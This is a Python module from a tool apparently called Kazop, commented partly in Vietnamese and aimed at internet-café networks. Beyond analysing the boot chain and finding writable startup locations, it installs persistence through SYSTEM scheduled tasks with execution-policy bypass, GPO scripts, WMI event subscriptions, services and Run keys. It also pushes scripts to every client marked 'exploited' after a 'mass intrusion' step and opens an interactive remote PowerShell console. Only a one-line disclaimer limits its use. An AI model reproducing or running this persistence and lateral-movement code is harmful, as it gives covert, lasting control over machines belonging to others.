"""
Kazop - Module 8: Boot Chain Manager
Quản lý boot chain, inject script, và quản lý client boot.
Dành cho CHỦ PHÒNG NET quản lý hệ thống và pentest boot chain.

⚠ CHỈ sử dụng trên hệ thống BẠN ĐƯỢC PHÉP kiểm tra!
"""
import os
import re
import time
from datetime import datetime
from core.banner import status, header, subheader, confirm, _c
from core.config import config
from core.utils import timestamp, run_ps, run_cmd, save_report


# ═══════════════════════════════════════════════════════════
# F39 — BOOT CHAIN ANALYSIS
# ═══════════════════════════════════════════════════════════
def f39_boot_chain_analysis(scanner):
    """Analyze full boot chain: PXE → vDisk → SuperPC → Windows."""
    header("F39 — Boot Chain Analysis")

    from colorama import Fore, Style

    boot_stages = []

    # Stage 1: PXE/DHCP Boot
    subheader("Stage 1: PXE / DHCP Boot")
    pxe_paths = [
        r"B:\TFTP",
        r"B:\tftpboot",
        r"C:\TFTP",
        r"B:\Bclient\NBMSClient\data",
    ]

    for path in pxe_paths:
        if os.path.isdir(path):
            status(f"PXE boot files: {path}", "ok")
            # Check boot config
            for f in os.listdir(path):
                if f.lower().endswith((".cfg", ".ini", ".conf", ".0", ".bcd")):
                    full = os.path.join(path, f)
                    boot_stages.append(("PXE", full))
                    status(f"  Boot file: {f}", "info")

    # Stage 2: vDisk Configuration
    subheader("Stage 2: vDisk / Virtual Disk")
    vdisk_configs = [
        r"B:\Bclient\NBMSClient\data\vDisk.ini",
        r"C:\vDisk\vDisk.ini",
        r"C:\SuperPC\data\vDisk.ini",
    ]

    for cfg in vdisk_configs:
        if os.path.isfile(cfg):
            status(f"vDisk config: {cfg}", "ok")
            try:
                with open(cfg, "r", errors="replace") as f:
                    content = f.read()
                boot_stages.append(("vDisk", cfg))

                # Parse important settings
                for line in content.split("\n"):
                    line = line.strip()
                    if "=" in line and not line.startswith("["):
                        key, val = line.split("=", 1)
                        status(f"  {key.strip()}: {val.strip()}", "info")
            except Exception as e:
                status(f"  Error reading: {e}", "error")

    # Stage 3: SuperPC / CCBoot config
    subheader("Stage 3: SuperPC / Disk Protection")
    superpc_paths = [
        r"G:\SuperPCClient",
        r"C:\SuperPC",
        r"D:\SuperPC",
    ]

    for path in superpc_paths:
        if os.path.isdir(path):
            status(f"SuperPC found: {path}", "ok")
            boot_stages.append(("SuperPC", path))
            for f in os.listdir(path):
                if f.lower().endswith((".ini", ".cfg", ".conf", ".xml")):
                    status(f"  Config: {f}", "info")

    # Stage 4: Windows Startup Chain
    subheader("Stage 4: Windows Startup Chain")

    startup_configs = [
        r"G:\start_config.ini",
        r"C:\start_config.ini",
        r"C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup",
    ]

    for path in startup_configs:
        if os.path.exists(path):
            status(f"Startup config: {path}", "ok")
            boot_stages.append(("Startup", path))

            if os.path.isfile(path):
                try:
                    with open(path, "r", errors="replace") as f:
                        content = f.read()
                    # List programs that run at boot
                    for line in content.split("\n"):
                        line = line.strip()
                        if line and not line.startswith(";") and not line.startswith("#"):
                            status(f"  Boot exec: {line[:80]}", "info")
                except Exception:
                    pass

    # Scheduled tasks at boot
    subheader("Boot-triggered Scheduled Tasks")
    stdout, _, _ = run_ps(
        'Get-ScheduledTask | Where-Object { '
        '$_.Triggers | Where-Object { $_ -is [CimInstance] -and '
        '$_.CimClass.CimClassName -eq "MSFT_TaskBootTrigger" } '
        '} | Select-Object TaskName, TaskPath, State | Format-Table -AutoSize'
    )
    if stdout:
        status("Boot-triggered tasks found:", "warn")
        print(f"  {stdout.strip()}")

    # Services set to Auto
    stdout, _, _ = run_ps(
        'Get-WmiObject Win32_Service | Where-Object { '
        '$_.StartMode -eq "Auto" -and $_.State -eq "Running" } | '
        'Sort-Object Name | Select-Object Name, DisplayName, PathName | '
        'Format-Table -AutoSize | Out-String -Width 200'
    )
    if stdout:
        lines = stdout.strip().split("\n")
        status(f"Auto-start services: {len(lines) - 2}", "info")

    # Summary
    print(f"\n  {_c('Y')}═══ BOOT CHAIN SUMMARY ═══{_c('R')}")
    print(f"  {'Stage':<12} {'Component':<20} {'Path'}")
    print(f"  {'─'*12} {'─'*20} {'─'*40}")
    for stage, path in boot_stages:
        print(f"  {stage:<12} {'Config':<20} {path}")

    return boot_stages


# ═══════════════════════════════════════════════════════════
# F40 — STARTUP SCRIPT INJECTION (Test)
# ═══════════════════════════════════════════════════════════
def f40_startup_inject_test(scanner):
    """Test if startup scripts can be injected into boot chain."""
    header("F40 — Startup Script Injection Test")

    from colorama import Fore, Style

    injection_points = []

    # Check start_config.ini writability
    start_configs = [r"G:\start_config.ini", r"C:\start_config.ini"]
    for cfg in start_configs:
        if os.path.isfile(cfg):
            stdout, _, _ = run_cmd(f'icacls "{cfg}"', timeout=10, shell=True)
            if stdout:
                writable = any(x in stdout for x in ["(F)", "(M)", "(W)", "Everyone", "Users"])
                if writable:
                    injection_points.append({
                        "path": cfg,
                        "type": "start_config",
                        "risk": "CRITICAL",
                        "desc": "start_config.ini is writable — can inject boot commands"
                    })
                    status(f"start_config.ini WRITABLE: {cfg}", "critical")
                else:
                    status(f"start_config.ini restricted: {cfg}", "ok")

    # Check common startup folders
    startup_dirs = [
        r"C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup",
        os.path.expandvars(r"%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"),
    ]

    for sd in startup_dirs:
        if os.path.isdir(sd):
            # Test writability by checking ACL
            stdout, _, _ = run_cmd(f'icacls "{sd}"', timeout=10, shell=True)
            if stdout and any(x in stdout for x in ["(F)", "(M)", "(W)"]):
                injection_points.append({
                    "path": sd,
                    "type": "startup_folder",
                    "risk": "HIGH",
                    "desc": "Startup folder writable — can drop scripts"
                })
                status(f"Startup folder writable: {sd}", "warn")

    # Check Group Policy startup scripts
    gpo_scripts = [
        r"C:\Windows\System32\GroupPolicy\Machine\Scripts\Startup",
        r"C:\Windows\System32\GroupPolicy\User\Scripts\Logon",
    ]

    for gpo in gpo_scripts:
        if os.path.isdir(gpo):
            stdout, _, _ = run_cmd(f'icacls "{gpo}"', timeout=10, shell=True)
            if stdout and any(x in stdout for x in ["(F)", "(M)", "(W)"]):
                injection_points.append({
                    "path": gpo,
                    "type": "gpo_startup",
                    "risk": "CRITICAL",
                    "desc": "GPO startup scripts writable"
                })
                status(f"GPO script folder writable: {gpo}", "critical")

    # Check SuperPC writable paths
    superpc_exe = [
        r"G:\SuperPCClient\SuperPC.exe",
        r"G:\SuperPCClient\config.ini",
    ]
    for path in superpc_exe:
        if os.path.exists(path):
            stdout, _, _ = run_cmd(f'icacls "{path}"', timeout=10, shell=True)
            if stdout and any(x in stdout for x in ["(F)", "(M)", "(W)", "Everyone"]):
                injection_points.append({
                    "path": path,
                    "type": "superpc_config",
                    "risk": "CRITICAL",
                    "desc": "SuperPC config writable — can modify boot behavior"
                })
                status(f"SuperPC writable: {path}", "critical")

    # Summary
    print(f"\n  {Fore.YELLOW}═══ INJECTION POINTS ═══{Style.RESET_ALL}")
    print(f"  {'#':<4} {'Risk':<10} {'Type':<18} {'Path'}")
    print(f"  {'─'*4} {'─'*10} {'─'*18} {'─'*50}")
    for i, ip_item in enumerate(injection_points, 1):
        risk_color = Fore.RED if ip_item["risk"] == "CRITICAL" else Fore.YELLOW
        print(f"  {i:<4} {risk_color}{ip_item['risk']:<10}{Style.RESET_ALL} "
              f"{ip_item['type']:<18} {ip_item['path']}")

    if not injection_points:
        status("No writable injection points found — boot chain is secured.", "ok")
    else:
        status(f"{len(injection_points)} injection points found!", "critical")

    return injection_points


# ═══════════════════════════════════════════════════════════
# F41 — DEPLOY BOOT SCRIPT (Cho chủ phòng)
# ═══════════════════════════════════════════════════════════
def f41_deploy_boot_script(scanner):
    """Deploy a PowerShell/batch script to run at client boot.
    Dành cho chủ phòng: thêm script chạy khi client reboot."""
    header("F41 — Deploy Boot Script")

    from colorama import Fore, Style

    print(f"""
  {Fore.YELLOW}═══ BOOT SCRIPT DEPLOYMENT ═══{Style.RESET_ALL}

  Deploy scripts to run when clients boot / reboot.
  Methods available:

  {Fore.CYAN}[1]{Style.RESET_ALL} Scheduled Task (boot trigger) — chạy khi máy khởi động
  {Fore.CYAN}[2]{Style.RESET_ALL} GPO Startup Script — script Group Policy
  {Fore.CYAN}[3]{Style.RESET_ALL} Startup Folder — drop vào folder Startup
  {Fore.CYAN}[4]{Style.RESET_ALL} WMI Event Subscription — persistent trigger
  {Fore.CYAN}[5]{Style.RESET_ALL} Service (sc create) — tạo service tự chạy
  {Fore.CYAN}[6]{Style.RESET_ALL} Registry Run Key — HKLM\\..\\Run
  {Fore.CYAN}[7]{Style.RESET_ALL} Edit start_config.ini — sửa boot config quán NET
""")

    choice = input(f"  {Fore.GREEN}kazop{Style.RESET_ALL}:{Fore.CYAN}boot{Style.RESET_ALL}> ").strip()

    if choice == "1":
        _deploy_scheduled_task()
    elif choice == "2":
        _deploy_gpo_script()
    elif choice == "3":
        _deploy_startup_folder()
    elif choice == "4":
        _deploy_wmi_subscription()
    elif choice == "5":
        _deploy_service()
    elif choice == "6":
        _deploy_registry_run()
    elif choice == "7":
        _edit_start_config()
    else:
        status("Invalid choice.", "warn")


def _deploy_scheduled_task():
    """Create a scheduled task that runs at boot."""
    subheader("Deploy via Scheduled Task")

    name = input("  Task name: ").strip() or "KazopBootScript"
    script_path = input("  Script path (ps1/bat/exe): ").strip()

    if not script_path:
        status("No script path given.", "warn")
        return

    # Option: local or remote
    target_ip = input("  Target IP (ENTER for local): ").strip()

    if target_ip:
        # Remote deployment via WMI
        status(f"Deploying to remote: {target_ip}", "run")

        cmd = (
            f'$action = New-ScheduledTaskAction -Execute "powershell.exe" '
            f'-Argument "-ExecutionPolicy Bypass -File \'{script_path}\'";\n'
            f'$trigger = New-ScheduledTaskTrigger -AtStartup;\n'
            f'$principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -RunLevel Highest;\n'
            f'$task = New-ScheduledTask -Action $action -Trigger $trigger -Principal $principal;\n'
            f'Invoke-Command -ComputerName {target_ip} -ScriptBlock {{\n'
            f'  Register-ScheduledTask -TaskName "{name}" -InputObject $using:task -Force\n'
            f'}}'
        )
    else:
        # Local deployment
        cmd = (
            f'$action = New-ScheduledTaskAction -Execute "powershell.exe" '
            f'-Argument "-ExecutionPolicy Bypass -File \'{script_path}\'";\n'
            f'$trigger = New-ScheduledTaskTrigger -AtStartup;\n'
            f'$principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -RunLevel Highest;\n'
            f'Register-ScheduledTask -TaskName "{name}" -Action $action '
            f'-Trigger $trigger -Principal $principal -Force'
        )

    print(f"\n  Command to execute:\n  {cmd[:200]}...")

    if confirm("Deploy this scheduled task?"):
        stdout, stderr, rc = run_ps(cmd)
        if rc == 0:
            status(f"Task '{name}' deployed!", "ok")
        else:
            status(f"Failed: {stderr[:100] if stderr else 'unknown error'}", "error")


def _deploy_gpo_script():
    """Add a script to GPO startup."""
    subheader("Deploy via GPO Startup Script")

    script_path = input("  Script path: ").strip()
    if not script_path:
        return

    gpo_dir = r"C:\Windows\System32\GroupPolicy\Machine\Scripts\Startup"

    if not os.path.isdir(gpo_dir):
        os.makedirs(gpo_dir, exist_ok=True)

    dest = os.path.join(gpo_dir, os.path.basename(script_path))

    if confirm(f"Copy {script_path} to {dest}?"):
        stdout, _, rc = run_cmd(f'copy "{script_path}" "{dest}"', timeout=10, shell=True)
        if rc == 0:
            # Update scripts.ini
            ini_path = os.path.join(gpo_dir, "scripts.ini")
            # Get next index
            idx = 0
            if os.path.isfile(ini_path):
                with open(ini_path, "r") as f:
                    for line in f:
                        if "CmdLine" in line:
                            idx += 1

            with open(ini_path, "a") as f:
                if idx == 0:
                    f.write("[Startup]\n")
                f.write(f"{idx}CmdLine={os.path.basename(script_path)}\n")
                f.write(f"{idx}Parameters=\n")

            # Refresh GP
            run_cmd("gpupdate /force", timeout=30, shell=True)
            status("GPO script deployed + group policy updated!", "ok")
        else:
            status("Copy failed!", "error")


def _deploy_startup_folder():
    """Drop script to Startup folder."""
    subheader("Deploy to Startup Folder")

    script_path = input("  Script path: ").strip()
    if not script_path:
        return

    targets = [
        r"C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup",
    ]

    for target in targets:
        if os.path.isdir(target):
            dest = os.path.join(target, os.path.basename(script_path))
            if confirm(f"Copy to {dest}?"):
                stdout, _, rc = run_cmd(f'copy "{script_path}" "{dest}"', timeout=10, shell=True)
                if rc == 0:
                    status(f"Deployed to: {dest}", "ok")
                else:
                    status("Copy failed!", "error")


def _deploy_wmi_subscription():
    """Create WMI event subscription for persistence."""
    subheader("Deploy WMI Event Subscription")

    script_path = input("  Script/command to execute: ").strip()
    name = input("  Subscription name: ").strip() or "KazopWMI"

    if not script_path:
        return

    cmd = f"""
$FilterArgs = @{{
    Name = '{name}_Filter'
    EventNameSpace = 'root\\cimv2'
    QueryLanguage = 'WQL'
    Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 60"
}}
$Filter = Set-WmiInstance -Namespace root/subscription -Class __EventFilter -Arguments $FilterArgs

$ConsumerArgs = @{{
    Name = '{name}_Consumer'
    CommandLineTemplate = '{script_path}'
}}
$Consumer = Set-WmiInstance -Namespace root/subscription -Class CommandLineEventConsumer -Arguments $ConsumerArgs

$BindingArgs = @{{
    Filter = $Filter
    Consumer = $Consumer
}}
Set-WmiInstance -Namespace root/subscription -Class __FilterToConsumerBinding -Arguments $BindingArgs
"""

    if confirm("Create WMI event subscription?"):
        stdout, stderr, rc = run_ps(cmd)
        if rc == 0:
            status("WMI subscription created!", "ok")
        else:
            status(f"Failed: {stderr[:100] if stderr else ''}", "error")


def _deploy_service():
    """Create a Windows service."""
    subheader("Deploy as Windows Service")

    exe_path = input("  Executable path: ").strip()
    name = input("  Service name: ").strip() or "KazopSvc"
    display = input("  Display name: ").strip() or "Kazop Boot Service"

    if not exe_path:
        return

    cmd = f'sc create "{name}" binPath= "{exe_path}" start= auto DisplayName= "{display}"'

    if confirm(f"Create service: {name}?"):
        stdout, _, rc = run_cmd(cmd, timeout=15, shell=True)
        if rc == 0:
            status(f"Service '{name}' created!", "ok")
            run_cmd(f'sc start "{name}"', timeout=15, shell=True)
            status("Service started!", "ok")
        else:
            status("Failed!", "error")


def _deploy_registry_run():
    """Add to registry Run key."""
    subheader("Deploy via Registry Run Key")

    exe_path = input("  Path to execute: ").strip()
    name = input("  Key name: ").strip() or "KazopBoot"

    hives = [
        ("HKLM (all users)", r"HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"),
        ("HKCU (current)", r"HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"),
    ]

    print("  Target:")
    for i, (desc, _) in enumerate(hives, 1):
        print(f"  [{i}] {desc}")

    choice = input("  > ").strip()
    idx = int(choice) - 1 if choice.isdigit() else 0

    desc, hive = hives[idx]

    if confirm(f"Add '{name}' to {desc}?"):
        cmd = f'Set-ItemProperty -Path "{hive}" -Name "{name}" -Value "{exe_path}"'
        stdout, stderr, rc = run_ps(cmd)
        if rc == 0:
            status(f"Registry key added: {name}", "ok")
        else:
            status(f"Failed: {stderr[:100] if stderr else ''}", "error")


def _edit_start_config():
    """Edit start_config.ini — Internet café boot config."""
    subheader("Edit start_config.ini")

    configs = [r"G:\start_config.ini", r"C:\start_config.ini"]
    found = None

    for cfg in configs:
        if os.path.isfile(cfg):
            found = cfg
            break

    if not found:
        path = input("  start_config.ini path: ").strip()
        if not path or not os.path.isfile(path):
            status("File not found.", "error")
            return
        found = path

    status(f"Editing: {found}", "info")

    try:
        with open(found, "r", errors="replace") as f:
            content = f.read()

        print(f"\n  Current contents:")
        for i, line in enumerate(content.split("\n"), 1):
            print(f"  {i:3}: {line}")

        print(f"\n  Options:")
        print(f"  [1] Add a new startup command")
        print(f"  [2] Remove a line")
        print(f"  [3] Open in notepad")

        choice = input("  > ").strip()

        if choice == "1":
            new_cmd = input("  Command to add: ").strip()
            if new_cmd and confirm(f"Add '{new_cmd}' to {found}?"):
                with open(found, "a") as f:
                    f.write(f"\n{new_cmd}")
                status("Command added!", "ok")

        elif choice == "2":
            line_num = input("  Line number to remove: ").strip()
            if line_num.isdigit():
                lines = content.split("\n")
                idx = int(line_num) - 1
                if 0 <= idx < len(lines):
                    removed = lines.pop(idx)
                    if confirm(f"Remove: '{removed}'?"):
                        with open(found, "w") as f:
                            f.write("\n".join(lines))
                        status("Line removed!", "ok")

        elif choice == "3":
            os.system(f'notepad "{found}"')

    except Exception as e:
        status(f"Error: {e}", "error")


# ═══════════════════════════════════════════════════════════
# F42 — MASS BOOT SCRIPT DEPLOYMENT
# ═══════════════════════════════════════════════════════════
def f42_mass_boot_deploy(scanner):
    """Deploy a boot script to ALL client machines remotely."""
    header("F42 — Mass Boot Script Deployment")

    from colorama import Fore, Style

    machines = config.get("_mass_machines", [])
    clients = [m for m in machines if m.role == "client" and m.exploited]

    if not clients:
        status("No exploitable clients. Run mass intrusion first.", "warn")
        return

    print(f"""
  {Fore.YELLOW}Deploy script to {len(clients)} client machines{Style.RESET_ALL}

  {Fore.CYAN}[1]{Style.RESET_ALL} Scheduled Task (boot trigger)
  {Fore.CYAN}[2]{Style.RESET_ALL} Registry Run key
  {Fore.CYAN}[3]{Style.RESET_ALL} Custom PowerShell command
""")

    method = input("  Method: ").strip()
    script_path = input("  Script/command path: ").strip()
    task_name = input("  Name: ").strip() or "KazopDeploy"

    if not script_path:
        return

    if not confirm(f"Deploy to {len(clients)} machines?"):
        return

    success = []
    failed = []

    for m in clients:
        status(f"  Deploying to {m.ip}...", "run")

        if method == "1":
            cmd = (
                f'Invoke-Command -ComputerName {m.ip} -ScriptBlock {{\n'
                f'  $a = New-ScheduledTaskAction -Execute "powershell.exe" '
                f'-Argument "-EP Bypass -File \'{script_path}\'";\n'
                f'  $t = New-ScheduledTaskTrigger -AtStartup;\n'
                f'  $p = New-ScheduledTaskPrincipal -UserId "SYSTEM" -RunLevel Highest;\n'
                f'  Register-ScheduledTask -TaskName "{task_name}" '
                f'-Action $a -Trigger $t -Principal $p -Force\n'
                f'}}'
            )
        elif method == "2":
            cmd = (
                f'Invoke-Command -ComputerName {m.ip} -ScriptBlock {{\n'
                f'  Set-ItemProperty -Path "HKLM:\\SOFTWARE\\Microsoft\\Windows\\'
                f'CurrentVersion\\Run" -Name "{task_name}" -Value "{script_path}"\n'
                f'}}'
            )
        elif method == "3":
            cmd = (
                f'Invoke-Command -ComputerName {m.ip} -ScriptBlock {{\n'
                f'  {script_path}\n'
                f'}}'
            )
        else:
            continue

        stdout, stderr, rc = run_ps(cmd)
        if rc == 0:
            success.append(m.ip)
            status(f"  {m.ip} — OK", "ok")
        else:
            failed.append(m.ip)
            status(f"  {m.ip} — FAILED", "error")

    # Summary
    print(f"\n  {Fore.YELLOW}═══ MASS DEPLOYMENT RESULTS ═══{Style.RESET_ALL}")
    print(f"  Success: {Fore.GREEN}{len(success)}{Style.RESET_ALL}/{len(clients)}")
    print(f"  Failed:  {Fore.RED}{len(failed)}{Style.RESET_ALL}/{len(clients)}")

    if failed:
        print(f"  Failed IPs: {', '.join(failed)}")


# ═══════════════════════════════════════════════════════════
# F43 — REMOTE POWERSHELL CONSOLE
# ═══════════════════════════════════════════════════════════
def f43_remote_console(scanner):
    """Interactive remote PowerShell console to any machine."""
    header("F43 — Remote PowerShell Console")

    from colorama import Fore, Style

    machines = config.get("_mass_machines", [])

    # Show available targets
    if machines:
        print(f"  {Fore.YELLOW}Available targets:{Style.RESET_ALL}")
        for i, m in enumerate(machines[:20], 1):
            exp = f"{Fore.RED}★{Style.RESET_ALL}" if m.exploited else " "
            print(f"  {exp} {i:3}. {m.ip:<16} {m.role:<10} {m.hostname or '?'}")

    target_ip = input(f"\n  Target IP: ").strip()
    if not target_ip:
        return

    print(f"\n  {Fore.CYAN}Remote console to {target_ip}{Style.RESET_ALL}")
    print(f"  Type 'exit' to quit, 'help' for commands\n")

    while True:
        try:
            cmd = input(f"  {Fore.RED}{target_ip}{Style.RESET_ALL}> ").strip()

            if not cmd:
                continue
            if cmd.lower() in ("exit", "quit"):
                break
            if cmd.lower() == "help":
                print(f"""
  Built-in commands:
    sysinfo     — Get system info
    processes   — List processes
    services    — List running services
    users       — List local users
    shares      — List network shares
    firewall    — Check firewall status
    tasklist    — Running tasks
    netstat     — Network connections
    whoami      — Current user context
    upload <src> <dst>  — Upload file
    download <src> <dst> — Download file
    screenshot  — Take screenshot (save to reports)
    exit        — Quit console
""")
                continue

            # Built-in shortcuts
            builtins = {
                "sysinfo": "Get-WmiObject Win32_OperatingSystem | Select-Object Caption, BuildNumber, OSArchitecture, TotalVisibleMemorySize | Format-List",
                "processes": "Get-Process | Sort-Object CPU -Descending | Select-Object -First 20 Name, Id, CPU, WorkingSet | Format-Table",
                "services": "Get-Service | Where-Object { $_.Status -eq 'Running' } | Select-Object Name, DisplayName | Format-Table",
                "users": "Get-LocalUser | Select-Object Name, Enabled, LastLogon | Format-Table",
                "shares": "Get-SmbShare | Select-Object Name, Path, Description | Format-Table",
                "firewall": "Get-NetFirewallProfile | Select-Object Name, Enabled | Format-Table",
                "tasklist": "tasklist /V /FO TABLE",
                "netstat": "netstat -an | Select-String 'ESTABLISHED|LISTENING'",
                "whoami": "whoami /all",
            }

            if cmd.lower() in builtins:
                cmd = builtins[cmd.lower()]

            # Execute remotely
            ps_cmd = (
                f'Invoke-Command -ComputerName {target_ip} -ScriptBlock {{ {cmd} }}'
            )

            stdout, stderr, rc = run_ps(ps_cmd)

            if stdout:
                print(f"  {stdout.strip()}")
            if stderr:
                print(f"  {Fore.RED}{stderr.strip()}{Style.RESET_ALL}")

        except KeyboardInterrupt:
            print(f"\n  {Fore.YELLOW}Ctrl+C — Type 'exit' to quit{Style.RESET_ALL}")


def run_all(scanner):
    """Run all boot management flows."""
    f39_boot_chain_analysis(scanner)
    f40_startup_inject_test(scanner)
